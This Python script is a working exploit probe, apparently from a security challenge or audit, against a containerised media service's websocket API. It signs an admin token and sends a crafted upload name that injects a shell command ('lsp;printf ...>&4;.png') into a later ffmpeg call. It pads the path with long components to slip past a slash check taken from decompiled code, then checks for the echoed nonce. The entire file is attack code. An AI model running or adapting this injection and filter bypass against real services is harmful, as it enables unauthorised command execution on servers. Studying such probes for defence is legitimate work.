#!/usr/bin/env python3
from __future__ import annotations

import json
import os
import shutil
import signal
import time
from pathlib import Path

import ws_failed_auth_state_overwrite_probe as base


ATTEMPT = Path(__file__).resolve().parent
OUT = ATTEMPT / "process_name_longslash_selfseed_probe"
NONCE = "LSPWN9"


def configure() -> None:
    base.OUT = OUT
    base.RUNTIME = OUT / "runtime"
    base.SOCKDIR = OUT / "sock"
    base.SOCK = base.SOCKDIR / "whws.sock"
    base.NAME = f"whcms-codex09-longslash-{os.getpid()}"
    base.PROCESS_NAME = "unused.png"


def j(obj: dict) -> str:
    return json.dumps(obj, separators=(",", ":"))


def payload_top() -> str:
    # When ffmpeg later runs `ffmpeg ... -i <this-name> ...`, this writes a
    # valid unmasked server-to-client websocket text frame containing NONCE.
    return "lsp;printf '\\201\\006" + NONCE + "'>&4;.png"


def long_slash_name() -> str:
    # The decompiled check allows slashes only when the final constructed path
    # exceeds 0x1ff.  Components stay below NAME_MAX while total path crosses it.
    return "/".join(
        [
            payload_top(),
            "inner.png",
            "a" * 220,
            "b" * 220,
            "leaf",
        ]
    )


def upload_tree() -> list[str]:
    root = base.RUNTIME / "uploads"
    if not root.exists():
        return []
    return sorted(str(p.relative_to(root)) for p in root.rglob("*"))


def recv_payloads(test: dict) -> list[str]:
    return [ev.get("value", "") for ev in test.get("events", []) if ev.get("kind") == "recv"]


def run_case(token: str, label: str, first_name: str, second_name: str) -> dict:
    frames = [
        j({"type": "auth", "token": token}),
        j({"type": "process", "name": first_name}),
        j({"type": "process", "name": second_name}),
    ]
    return base.ws_raw(label, frames)


def main() -> int:
    configure()
    base.reset_runtime()
    whale_dir = base.RUNTIME / "uploads" / "whale"
    if whale_dir.exists():
        shutil.rmtree(whale_dir)
    whale_dir.mkdir(parents=True, exist_ok=True)
    base.chmod_tree(OUT)

    report: dict = {
        "nonce": NONCE,
        "long_slash_name": long_slash_name(),
        "short_slash_name": payload_top() + "/inner.png/leaf",
        "tests": [],
    }
    proc = None
    try:
        proc = base.start_container()
        token = base.sign_token("whale", "admin")
        report["token_prefix"] = token[:40]
        report["initial_upload_tree"] = upload_tree()
        report["tests"].append(run_case(token, "short_slash_rejected", report["short_slash_name"], "after-short"))
        report["after_short_tree"] = upload_tree()
        report["tests"].append(run_case(token, "long_slash_selfseed", report["long_slash_name"], "after-long"))
        # A separate connection confirms persistence and gives the top-level
        # self-created directory another enumeration pass.
        report["tests"].append(run_case(token, "long_slash_second_connection", "after-long-2", "after-long-3"))
        report["final_upload_tree"] = upload_tree()
        for name in ["inner.stdout", "inner.stderr", "signer.stdout", "signer.stderr", "docker.stdout", "docker.stderr"]:
            p = OUT / name
            report[name] = p.read_text(errors="replace")[-6000:] if p.exists() else ""
    finally:
        base.run(["docker", "rm", "-f", base.NAME], timeout=20)
        if proc and proc.poll() is None:
            proc.send_signal(signal.SIGTERM)
            try:
                proc.wait(timeout=2)
            except Exception:
                proc.kill()
        time.sleep(0.2)

    summary = {
        "nonce": NONCE,
        "top_component": payload_top(),
        "long_name_len": len(report["long_slash_name"]),
        "short_name_len": len(report["short_slash_name"]),
        "recv_by_label": {t["label"]: recv_payloads(t) for t in report["tests"]},
        "nonce_payload_labels": [
            t["label"] for t in report["tests"] if any(NONCE in p for p in recv_payloads(t))
        ],
        "process_ok_labels": [
            t["label"] for t in report["tests"] if any('"process","ok":true' in p for p in recv_payloads(t))
        ],
        "created_top_entries": [p for p in report.get("final_upload_tree", []) if p.startswith("whale/lsp;")],
        "final_tree_sample": report.get("final_upload_tree", [])[:40],
    }
    report["summary"] = summary
    OUT.mkdir(parents=True, exist_ok=True)
    (OUT / "report.json").write_text(json.dumps(report, indent=2) + "\n")
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
    print(json.dumps(summary, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
